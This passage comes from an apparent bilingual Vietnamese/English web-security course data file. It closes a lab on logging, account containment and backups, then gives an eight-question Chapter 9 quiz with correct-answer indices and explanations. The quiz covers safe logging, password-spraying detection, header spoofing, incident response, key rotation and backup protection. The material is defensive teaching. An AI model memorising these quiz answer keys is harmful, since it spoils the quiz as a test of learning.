<li>Log: chỉ liệt kê trường được ghi. Dòng chèn giả giờ chỉ còn là một request 401 bình thường, email của nó đã thành HMAC.</li>
<li>Khoá <code>lab-only-key</code> chỉ để lab chạy được. Dự án thật: đọc từ biến môi trường và <em>từ chối khởi động</em> nếu thiếu.</li>
<li><code>detect</code> viết cho dễ đọc, mỗi sự kiện quét lại cả mảng; dữ liệu lớn thì phải giữ bộ đếm theo cửa sổ.</li>
<li>Cách ly gồm ba việc: <code>locked</code> chặn cả token lẫn đăng nhập mới, <code>sv += 1</code> giết vĩnh viễn token cũ, <code>passwordResetRequired</code> ghi nhớ rằng mật khẩu đã lộ. Lab không có route đặt lại mật khẩu nên không chỗ nào đọc cờ này: người vận hành phải đặt lại mật khẩu rồi mới mở khoá. Dự án thật nên để code từ chối đăng nhập chừng nào cờ còn bật. Nếu mở khoá khi chưa đổi mật khẩu, kẻ trộm đăng nhập lại được ngay.
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Khoá + tăng sv</span><span class="lz-d">Token cũ 401, đăng nhập mới 401.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Đặt lại mật khẩu</span><span class="lz-d">Qua kênh đã xác minh đúng chủ tài khoản.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Mở khoá</span><span class="lz-d">Mật khẩu cũ vô dụng, token cũ vẫn 401.</span></div>
</div></li>
<li><code>VACUUM INTO</code> tạo bản trần tạm trong thư mục sao lưu, đọc xong xoá ngay. Nếu tiến trình chết giữa chừng, tệp trần có thể còn lại: dự án thật nên đặt nó ở thư mục tạm riêng, hạn chế quyền và dọn khi khởi động.</li>
<li>Hàm so <code>sha256</code> chỉ có nghĩa khi giá trị đó cất tách khỏi tệp.</li>
<li>Với PostgreSQL, thay hai hàm sao lưu bằng <code>pg_dump</code>/<code>pg_restore</code> như Bài 9.4; câu hỏi kiểm dữ liệu giữ nguyên.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>01-incident-night.mjs my-app.mjs</code> và chỉ ra bằng ngón tay dòng log giả, các IP bịa, mật khẩu bị lộ.</li>
<li>Chỉ sửa <code>toLogLine</code> trong <code>my-app.mjs</code> (nhớ thêm <code>import { createHmac } from 'node:crypto'</code>), rồi chạy máy chấm.</li>
<li>Sửa <code>contain</code> và <code>sessionValid</code>, chạy cả hai script.</li>
<li>Khi đã có <code>detect</code> đạt, thử hạ ngưỡng rải mật khẩu từ 5 xuống 3 và xem ca nào đỏ.</li>
</ol><p><strong>Đạt khi:</strong> sau bước 2 có <code>SCORE 3/9</code>; sau bước 3 dòng <code>stolen token after contain():</code> ra <code>401</code> và C6 PASS; ở bước 4 C5 thành <code>FAIL</code> với chữ <code>false positive</code>.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Allowlist (danh sách cho phép)</span><span class="v">Chỉ những gì được liệt kê mới được ghi hay chấp nhận.</span></div>
<div class="kv"><span class="k">Request ID (mã định danh yêu cầu)</span><span class="v">Mã gắn vào mọi dòng log của một request.</span></div>
<div class="kv"><span class="k">Password spraying (rải mật khẩu)</span><span class="v">Một mật khẩu thử trên nhiều tài khoản.</span></div>
<div class="kv"><span class="k">Containment (cách ly)</span><span class="v">Chặn thiệt hại đang diễn ra với phạm vi hẹp nhất đủ dùng.</span></div>
<div class="kv"><span class="k">Session version (số phiên bản phiên)</span><span class="v">Tăng lên thì mọi token mang số cũ bị từ chối.</span></div>
<div class="kv"><span class="k">Restore drill (diễn tập khôi phục)</span><span class="v">Khôi phục thử vào nơi tách biệt và kiểm dữ liệu.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Log chỉ ghi trường được cho phép, một sự kiện một dòng JSON.</li>
<li>Chỉ tin header do proxy của mình đặt.</li>
<li>Phát hiện theo số thứ khác nhau trong cửa sổ thời gian, và luôn thử cả ca bình thường.</li>
<li>Cách ly xong phải thử lại token cũ.</li>
<li>Bằng chứng cần mã băm cất nơi khác.</li>
<li>Bản sao lưu chỉ được tin sau khi khôi phục thử và hỏi dữ liệu.</li>
</ul>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-1-log">
  <span class="lc-ico">🧾</span>
  <span class="lc-body"><span class="lc-title">Bài 9.1 — Ghi log bảo mật</span><span class="lc-sub">Ôn allowlist, che dữ liệu và request ID.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-2-phat-hien">
  <span class="lc-ico">📡</span>
  <span class="lc-body"><span class="lc-title">Bài 9.2 — Phát hiện tấn công</span><span class="lc-sub">Ôn cửa sổ trượt và thiết kế cảnh báo.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-3-ung-pho">
  <span class="lc-ico">🚒</span>
  <span class="lc-body"><span class="lc-title">Bài 9.3 — Xử lý sự cố</span><span class="lc-sub">Ôn bằng chứng, cách ly và xoay khoá.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">
  <span class="lc-ico">💾</span>
  <span class="lc-body"><span class="lc-title">Bài 9.4 — Sao lưu</span><span class="lc-sub">Ôn quy tắc 3-2-1 và diễn tập khôi phục.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Cheat Sheet</span><span class="lc-sub">Nên ghi gì và không được ghi gì.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/sqlite.html" target="_blank" rel="noopener">
  <span class="lc-ico">🗄️</span>
  <span class="lc-body"><span class="lc-title">Node.js — node:sqlite</span><span class="lc-sub">Tài liệu chính thức của database dùng trong lab.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/crypto.html" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">Node.js — node:crypto</span><span class="lc-sub">HMAC, SHA-256 và AES-256-GCM.</span></span>
</a>
</div>
`,
    },
    {
      title: "9.6 — Chapter 9 quiz|||9.6 — Kiểm tra Chương 9",
      slug: "sec-9-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống về ghi log an toàn, phát hiện tấn công, xử lý sự cố, sao lưu và chống mã độc tống tiền.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 9 · Quiz</span>
<h2>If an attack happens tonight, you can see it, stop it and recover from it</h2>
<p class="lead">Eight scenario questions on Chapter 9: safe security logging, attack detection, incident response, and backups. Read each snippet or situation, then choose what you would actually do.</p>
<div class="callout ok"><p><strong>Aim for 7/8 in 12 minutes.</strong> Two questions per lesson, in order from <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">9.1</a> to <a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">9.4</a>. Each answer comes with an explanation; reread the lesson for every one you miss.</p></div>
<h3>Self-check before you start</h3>
<ul>
<li>I can say which security events to log, and which values (password, OTP, token, cookie, keys in the URL) must never reach a log.</li>
<li>I can stop log injection and explain where a trustworthy Request ID comes from.</li>
<li>I can tell brute force, password spraying, IDOR probing and path scanning apart by what is being counted.</li>
<li>I can get the real client IP behind nginx and design alerts that do not flood the team.</li>
<li>I can order the first actions of an incident: evidence, containment, key rotation and fix, recovery and notification, post-mortem.</li>
<li>I can choose RPO (how much data may be lost) and RTO (how long the site may be down), and prove a backup works by restoring it.</li>
</ul>
<h3>How Chapter 9 fits together</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">9.1 · Record</span><span class="lz-t">Safe security logs</span><span class="lz-d">One-line JSON, allowlist and redaction, one Request ID per request.</span></div>
<div class="lz-step"><span class="lz-k">9.2 · Notice</span><span class="lz-t">Detection and alerts</span><span class="lz-d">Count 401, 403 and 404 along the right axis, then deduplicate and rank alerts.</span></div>
<div class="lz-step"><span class="lz-k">9.3 · Respond</span><span class="lz-t">Contain and rotate</span><span class="lz-d">Keep evidence, cut the attacker off narrowly, kill leaked keys, tell the truth.</span></div>
<div class="lz-step"><span class="lz-k">9.4 · Recover</span><span class="lz-t">Backups that restore</span><span class="lz-d">Copies the web server cannot destroy, tested by restore drills.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — taking "it ran" for "it works".</strong> This is the mistake the chapter keeps returning to. A log line exists but nobody is alerted. A key was changed in <code>.env</code> but the old one is still accepted. A backup job is green but nothing was ever restored. Before choosing an option, ask: <em>"What check would prove this really happened?"</em></p></div>
<p>Want hands-on practice first? Go back to <a href="/courses/web-security/learn?lessonSlug=sec-9-5-lab">Lab 9.5</a>. For further reading, see <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a> and <a href="/courses/log-tu-a-den-z">Reading &amp; Mastering Logs A–Z</a>.</p>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">See where A09:2025 Security Logging and Alerting Failures sits among the ten risks.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Cheat Sheet</span><span class="lc-sub">Review which events to record and which data to keep out of logs.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 9 · Kiểm tra</span>
<h2>Tối nay có bị tấn công, bạn vẫn thấy được, chặn được và khôi phục được</h2>
<p class="lead">Tám câu tình huống về Chương 9: ghi log bảo mật an toàn, phát hiện tấn công, xử lý sự cố và sao lưu. Đọc đoạn mã hoặc tình huống, rồi chọn việc bạn sẽ làm thật.</p>
<div class="callout ok"><p><strong>Mục tiêu: 7/8 trong 12 phút.</strong> Mỗi bài hai câu, theo thứ tự từ <a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">9.1</a> đến <a href="/courses/web-security/learn?lessonSlug=sec-9-4-sao-luu">9.4</a>. Câu nào cũng có giải thích; sai câu nào thì đọc lại đúng bài đó.</p></div>
<h3>Tự kiểm trước khi làm</h3>
<ul>
<li>Tôi làm được: nói rõ sự kiện bảo mật nào phải ghi log, và giá trị nào (mật khẩu, mã OTP dùng một lần, token, cookie, khoá nằm trên URL) không bao giờ được vào log.</li>
<li>Tôi làm được: chặn log injection (chèn giả dòng log) và giải thích Request ID (mã định danh yêu cầu) đáng tin lấy từ đâu.</li>
<li>Tôi làm được: phân biệt brute force (dò mật khẩu), password spraying (rải mật khẩu), dò IDOR (đổi id để đọc dữ liệu người khác) và path scanning (quét đường dẫn) dựa vào thứ đang được đếm.</li>
<li>Tôi làm được: lấy đúng IP thật phía sau nginx và thiết kế alert (cảnh báo) không làm đội bị ngập.</li>
<li>Tôi làm được: xếp đúng thứ tự khi có sự cố: giữ bằng chứng, containment (cách ly), key rotation (xoay khoá) và vá, khôi phục và thông báo, post-mortem (rút kinh nghiệm).</li>
<li>Tôi làm được: chọn RPO (được mất bao nhiêu dữ liệu) và RTO (web được ngừng bao lâu), và chứng minh bản sao lưu dùng được bằng cách khôi phục thử.</li>
</ul>
<h3>Ôn lại mạch Chương 9</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">9.1 · Ghi lại</span><span class="lz-t">Log bảo mật an toàn</span><span class="lz-d">JSON một dòng, danh sách cho phép và che dữ liệu, mỗi request một Request ID.</span></div>
<div class="lz-step"><span class="lz-k">9.2 · Nhận ra</span><span class="lz-t">Phát hiện và cảnh báo</span><span class="lz-d">Đếm 401, 403, 404 theo đúng trục, rồi gộp trùng và phân mức cảnh báo.</span></div>
<div class="lz-step"><span class="lz-k">9.3 · Ứng phó</span><span class="lz-t">Cách ly và xoay khoá</span><span class="lz-d">Giữ bằng chứng, chặn kẻ xấu đúng phạm vi, giết khoá đã lộ, nói đúng sự thật.</span></div>
<div class="lz-step"><span class="lz-k">9.4 · Khôi phục</span><span class="lz-t">Sao lưu khôi phục được</span><span class="lz-d">Bản sao mà máy chủ web không phá được, đã kiểm bằng diễn tập khôi phục.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng "đã chạy" nghĩa là "đã được".</strong> Đây là chỗ hay sai nhất, và cả chương cứ quay lại nó. Có dòng log nhưng không ai được báo. Đã đổi khoá trong <code>.env</code> nhưng khoá cũ vẫn được chấp nhận. Job sao lưu báo xanh nhưng chưa ai khôi phục thử. Trước khi chọn, hãy tự hỏi: <em>"Phép kiểm nào chứng minh việc này đã thật sự xảy ra?"</em></p></div>
<p>Muốn luyện tay trước? Quay lại <a href="/courses/web-security/learn?lessonSlug=sec-9-5-lab">Lab 9.5</a>. Đọc thêm (không bắt buộc) ở khoá <a href="/courses/incident-response">Incident Response &amp; SRE On-call</a> và <a href="/courses/log-tu-a-den-z">Reading &amp; Mastering Logs A–Z</a>.</p>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Xem A09:2025 Security Logging and Alerting Failures (lỗi ghi log và cảnh báo) nằm đâu trong mười rủi ro.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Logging_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Logging Cheat Sheet</span><span class="lc-sub">Ôn lại nên ghi sự kiện nào và giữ dữ liệu nào ngoài log.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "A login route runs: const { password, ...safe } = req.body; logger.info({ url: req.url, body: safe }). The body is { email, password, mfa: { otpCode } } and some old client calls /login?api_key=... What is the correct judgement?|||Route đăng nhập chạy: const { password, ...safe } = req.body; logger.info({ url: req.url, body: safe }). Body gồm { email, password, mfa: { otpCode } } và một client cũ gọi /login?api_key=... Nhận xét nào đúng?",
            "options": [
              "It is safe: the password was removed, and every other field is ordinary data useful for debugging|||An toàn: mật khẩu đã bị bóc ra, các trường còn lại là dữ liệu thường, có ích khi gỡ lỗi",
              "Only the format is wrong: once the logger writes one-line JSON, the nested values are hidden|||Chỉ sai định dạng: logger ghi JSON một dòng thì các giá trị lồng bên trong tự được giấu",
              "OTP, raw email and API key still leak: log only allowed fields and a clean path, plus central redaction|||OTP, email thô và API key vẫn lộ: chỉ ghi trường cho phép và đường dẫn sạch, kèm che tập trung",
              "Move the same line to debug level: then production may keep it because debug logs are private|||Chuyển nguyên dòng đó sang mức debug: production giữ được vì log debug là log riêng tư"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "EN: C is right (9.1): rest destructuring removes only the top-level password; mfa.otpCode stays nested, email is personal data, and req.url carries the query string with the key. Use an allowlist first and redaction as the safety net. B tempts because JSON feels 'safe', but JSON.stringify only escapes characters; it hides nothing.|||VI: C đúng (9.1): cú pháp ...safe chỉ bóc password ở tầng ngoài cùng; mfa.otpCode vẫn nằm lồng bên trong, email là dữ liệu cá nhân, còn req.url mang cả chuỗi sau dấu ? chứa khoá. Dùng danh sách cho phép trước, che đệ quy làm lưới đỡ. B hấp dẫn vì JSON nghe có vẻ an toàn, nhưng JSON.stringify chỉ thoát ký tự, không giấu gì."
          },
          {
            "question": "An Express API is reachable directly from the Internet (no proxy). It does: const requestId = req.headers['x-request-id'] || crypto.randomUUID(). A reviewer rejects the line. What is the right fix?|||Một API Express nhận request thẳng từ Internet (không qua proxy). Mã viết: const requestId = req.headers['x-request-id'] || crypto.randomUUID(). Người review không duyệt dòng này. Cách sửa đúng là gì?",
            "options": [
              "Generate the ID on the server; accept X-Request-Id only from a trusted proxy that overwrites it|||Máy chủ tự sinh mã; chỉ nhận X-Request-Id từ proxy tin cậy đã ghi đè header đó",
              "Keep the line, because writing the log with JSON.stringify makes any client-chosen ID trustworthy|||Giữ nguyên, vì ghi log bằng JSON.stringify thì mã nào client chọn cũng đáng tin",
              "Keep the line, but store the value in AsyncLocalStorage so each request is isolated and verified|||Giữ nguyên, nhưng cất giá trị vào AsyncLocalStorage để mỗi request được cách ly và xác minh",
              "Replace it with the client IP address, since one IP always stands for exactly one request|||Thay bằng địa chỉ IP của client, vì một IP luôn ứng với đúng một request"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "EN: A is right (9.1): with a direct client, the attacker can send the same ID thousands of times or a very long string and ruin tracing. Behind nginx, overwrite it with proxy_set_header X-Request-Id $request_id; a browser trace ID goes in a separate, regex-checked header (X-Client-Trace-Id). C tempts, but AsyncLocalStorage only carries a value through async calls; it does not validate it.|||VI: A đúng (9.1): client gọi thẳng thì kẻ xấu gửi cùng một mã hàng nghìn lần hoặc chuỗi rất dài, làm nát việc lần vết. Sau nginx thì ghi đè bằng proxy_set_header X-Request-Id $request_id; mã theo dõi từ trình duyệt đi header riêng (X-Client-Trace-Id) và kiểm bằng regex. C hấp dẫn, nhưng AsyncLocalStorage chỉ mang giá trị đi qua các hàm bất đồng bộ, không kiểm nó."
          },
          {
            "question": "Within one minute, one trusted IP gets 401 on 40 different accounts, exactly once per account. 'Lock after 5 failures' never fires. Which detection rule catches this?|||Trong một phút, một IP (lấy từ nguồn tin cậy) nhận 401 trên 40 tài khoản khác nhau, mỗi tài khoản đúng một lần. Luật 'khoá sau 5 lần sai' không hề kích hoạt. Luật phát hiện nào bắt được?",
            "options": [
              "Count failures per account and lower the lock threshold from 5 attempts to 3 attempts|||Đếm số lần sai theo từng tài khoản và hạ ngưỡng khoá từ 5 lần xuống 3 lần",
              "Count failures per (IP, account) pair and alert once one pair reaches 5 failures|||Đếm số lần sai theo cặp (IP, tài khoản) và báo khi một cặp đạt 5 lần",
              "Count distinct 404 paths per IP in a sliding window and alert on a sudden burst|||Đếm số đường dẫn 404 khác nhau theo IP trong cửa sổ trượt và báo khi tăng vọt",
              "Count distinct failing accounts per IP in a sliding window and alert on a burst|||Đếm số tài khoản khác nhau bị sai theo từng IP trong cửa sổ trượt và báo khi tăng vọt"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "EN: D is right (9.2): this is the password-spraying shape, one source and many accounts, so the signal is the number of distinct accounts per IP. B is the tempting one: the (IP, account) counter is for direct brute force, and here every pair has only 1 failure. If the attacker spreads over many IPs, add a system-wide 401 baseline.|||VI: D đúng (9.2): đây là hình dạng rải mật khẩu (password spraying), một nguồn đánh nhiều tài khoản, nên tín hiệu là SỐ TÀI KHOẢN KHÁC NHAU theo IP. B là bẫy: đếm theo cặp (IP, tài khoản) dùng cho dò trực diện (brute force), còn ở đây mỗi cặp chỉ sai 1 lần. Nếu kẻ xấu chia ra nhiều IP thì thêm ngưỡng tổng 401 toàn hệ thống."
          },
          {
            "question": "nginx has only: proxy_set_header X-Real-IP $remote_addr; and Express has app.set('trust proxy', 1). An attacker adds a made-up X-Forwarded-For header to every request. What happens to rate limiting and alerts based on req.ip?|||nginx chỉ có: proxy_set_header X-Real-IP $remote_addr; còn Express đặt app.set('trust proxy', 1). Kẻ tấn công tự thêm header X-Forwarded-For bịa vào mỗi request. Giới hạn tốc độ và cảnh báo dựa trên req.ip sẽ ra sao?",
            "options": [
              "Nothing changes: Express reads X-Real-IP first, so req.ip is still the real client address|||Không sao: Express đọc X-Real-IP trước, nên req.ip vẫn là địa chỉ thật của client",
              "They are fooled: req.ip comes from X-Forwarded-For, so nginx must overwrite that header|||Bị đánh lừa: req.ip lấy từ X-Forwarded-For, nên nginx phải ghi đè header này",
              "Nothing changes: nginx removes any X-Forwarded-For sent by a client before forwarding|||Không sao: nginx tự gỡ mọi X-Forwarded-For do client gửi trước khi chuyển tiếp",
              "They are fooled, and the fix is app.set('trust proxy', true) so every hop is trusted|||Bị đánh lừa, và cách sửa là app.set('trust proxy', true) để tin mọi chặng trung gian"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "EN: B is right (9.2): Express req.ip reads X-Forwarded-For, never X-Real-IP, and nginx passes a client header through unless you set it. Use proxy_set_header X-Forwarded-For $remote_addr (or $proxy_add_x_forwarded_for with the exact hop count) and block direct access to the app port. D makes it worse: trusting every hop lets the client's leftmost value win.|||VI: B đúng (9.2): req.ip của Express đọc X-Forwarded-For, không đọc X-Real-IP; nginx lại chuyển nguyên header client gửi nếu bạn không đặt. Dùng proxy_set_header X-Forwarded-For $remote_addr (hoặc $proxy_add_x_forwarded_for với đúng số tầng proxy) và chặn đường vào thẳng cổng app. D làm tệ hơn: tin mọi chặng thì giá trị ngoài cùng bên trái do client bịa sẽ được chọn."
          },
          {
            "question": "2 a.m.: a stolen session is exporting invoices through /api/invoices/export on your Docker VPS. The victim has other live sessions and the attacker can change IP. What should you do first?|||2 giờ sáng: một phiên bị đánh cắp đang rút hoá đơn qua /api/invoices/export trên VPS chạy Docker. Nạn nhân còn phiên khác đang sống và kẻ tấn công đổi được IP. Việc nên làm trước tiên là gì?",
            "options": [
              "Run docker compose down -v at once, then rebuild a clean stack and read whatever is left|||Chạy ngay docker compose down -v, dựng lại bộ mới sạch rồi đọc những gì còn sót",
              "Delete that one stolen session and block its IP, then go back to sleep and review later|||Xoá đúng phiên bị cắp và chặn IP đó, rồi đi ngủ, sáng ra xem lại",
              "Write the code fix and deploy it first, and only then start collecting logs for evidence|||Viết bản vá code và deploy trước, xong mới bắt đầu gom log làm bằng chứng",
              "Save logs with a SHA-256 kept off the server, then lock the account and pause that route|||Lưu log kèm mã SHA-256 cất ngoài máy chủ, rồi khoá tài khoản và tạm ngắt tuyến đó"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "EN: D is right (9.3): preserve evidence before changing state, then contain surgically: lock the account, raise sessionVersion (kills every session of that user), block the IP and switch off the export route while the rest of the site keeps working. B tempts because it is quick, but a second session and a new IP walk straight past it.|||VI: D đúng (9.3): giữ bằng chứng trước khi làm đổi trạng thái, rồi cách ly có mục tiêu: khoá tài khoản, tăng sessionVersion (giết mọi phiên của người đó), chặn IP, ngắt riêng tuyến xuất dữ liệu, phần còn lại của web vẫn chạy. B hấp dẫn vì nhanh, nhưng phiên thứ hai cộng IP mới đi qua dễ dàng."
          },
          {
            "question": "A teammate pushed .env, including the JWT signing key k1, to a public repository. Another proposes: 'Sign new tokens with k2 but keep verifying k1 for 24 hours so nobody gets logged out.' Your answer?|||Một bạn lỡ đẩy .env, có khoá ký JWT k1, lên kho công khai. Bạn khác đề xuất: 'Ký token mới bằng k2 nhưng vẫn chấp nhận k1 thêm 24 giờ cho người dùng khỏi bị đăng xuất.' Bạn trả lời thế nào?",
            "options": [
              "Agree: running two keys side by side is the standard zero-downtime rotation for any case|||Đồng ý: chạy song song hai khoá là cách xoay không gián đoạn chuẩn cho mọi trường hợp",
              "No need for new keys: remove the commit with git push --force and the leak is closed|||Không cần khoá mới: xoá commit bằng git push --force là vụ lộ được bịt lại",
              "Reject: drop k1 now, restart the app with k2, and check that a k1 token gets 401|||Không được: gỡ k1 ngay, khởi động lại app với k2, rồi thử token k1 phải nhận 401",
              "Edit .env on the server to k2 and stop there, since Node re-reads that file by itself|||Sửa .env trên máy chủ thành k2 là xong, vì Node tự đọc lại tệp đó"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "EN: C is right (9.3): a leaked key allows the attacker to sign any token, so keeping k1 for 24 hours keeps the door open for 24 hours. Users logging in again is the price. Dual-key overlap (A) is for planned rotation with no sign of leakage. Then rotate the other secrets in that file and check the logs for misuse.|||VI: C đúng (9.3): khoá đã lộ thì kẻ xấu tự ký được token bất kỳ, giữ k1 thêm 24 giờ là mở cửa thêm 24 giờ. Người dùng đăng nhập lại là cái giá chấp nhận. Chạy song song hai khoá (A) chỉ dành cho xoay định kỳ, chưa có dấu hiệu lộ. Sau đó xoay nốt các bí mật khác trong tệp và rà log xem có bị dùng chưa."
          },
          {
            "question": "The nightly script on your VPS uploads encrypted dumps with new timestamped names to R2, using an 'Object Read & Write' token for that bucket. An attacker takes over the VPS. What protects the old backups from deletion?|||Script đêm trên VPS tải bản dump đã mã hoá, mỗi đêm một tên theo thời gian, lên R2 bằng token 'Object Read & Write' của bucket đó. Kẻ tấn công chiếm được VPS. Cái gì bảo vệ các bản cũ khỏi bị xoá?",
            "options": [
              "A bucket lock rule with a retention period, managed by an account whose login is not on the VPS|||Luật bucket lock có thời hạn giữ, do tài khoản quản trị không để thông tin đăng nhập trên VPS đặt",
              "The new file name each night, because a token cannot touch objects that were uploaded earlier|||Tên mới mỗi đêm, vì token không đụng được vào các object đã tải lên từ trước",
              "The public-key encryption, because a file the attacker cannot decrypt also cannot be removed|||Mã hoá bằng khoá công khai, vì tệp kẻ xấu không giải mã được thì cũng không xoá được",
              "A second bucket that mirrors the first one every hour using the very same token on the VPS|||Một bucket thứ hai soi gương bucket đầu mỗi giờ, dùng đúng token đang để trên VPS"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "EN: A is right (9.4): that token can still overwrite and delete, so the protection must be a rule on the bucket that the token cannot change. Encryption (C) protects secrecy, not existence. A mirror with the same key copies the damage. Test it: with that exact key, try to delete and overwrite a test object.|||VI: A đúng (9.4): token đó vẫn ghi đè và xoá được, nên thứ chặn phải là luật đặt trên bucket mà token không sửa nổi. Mã hoá (C) giữ bí mật nội dung, không giữ cho tệp còn tồn tại. Bucket soi gương dùng chung khoá thì chép luôn cả thảm hoạ. Nhớ thử: dùng đúng khoá đó xoá và ghi đè một object thử."
          },
          {
            "question": "Cron has run 'pg_dump shop | gzip > /backup/latest.sql.gz' (no pipefail) for months and always reports success. Which change gives real evidence that you can recover?|||Cron chạy 'pg_dump shop | gzip > /backup/latest.sql.gz' (không có pipefail) suốt nhiều tháng và lần nào cũng báo thành công. Thay đổi nào cho bạn bằng chứng thật là khôi phục được?",
            "options": [
              "Check each night that latest.sql.gz exists and that its size is greater than zero bytes|||Mỗi đêm kiểm tệp latest.sql.gz có tồn tại và dung lượng lớn hơn 0 byte",
              "Add pipefail and dated names, then restore into a separate database and check the data|||Thêm pipefail và tên theo ngày, rồi khôi phục vào database riêng và kiểm dữ liệu",
              "Record a SHA-256 of each file right after the dump and compare it again the next day|||Ghi SHA-256 của tệp ngay sau khi dump và hôm sau so lại cho khớp",
              "Add a streaming replica of PostgreSQL, so the dump file is no longer needed at all|||Thêm một replica PostgreSQL chạy theo máy chính, khỏi cần tệp dump nữa"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "EN: B is right (9.4): without pipefail a failed pg_dump still exits 0 and gzip leaves a tiny valid file. Fix the exit code, stop overwriting one name, and run a restore drill that stops on the first error and checks row counts and the newest record against your RPO. A passes an empty-input gzip (it is not 0 bytes); a matching hash (C) only says the file did not change, even if it was rubbish from the start.|||VI: B đúng (9.4): thiếu pipefail thì pg_dump hỏng vẫn ra mã thoát 0, gzip để lại một tệp bé xíu hợp lệ. Sửa mã thoát, đừng ghi đè một tên, và diễn tập khôi phục: dừng ngay ở lỗi đầu, kiểm số dòng và bản ghi mới nhất so với RPO. Cách A cho qua tệp gzip rỗng ruột (nó không phải 0 byte); hash khớp (C) chỉ nói tệp không đổi, kể cả khi từ đầu đã là rác."
          }
        ]
      },
    },
  ],
};
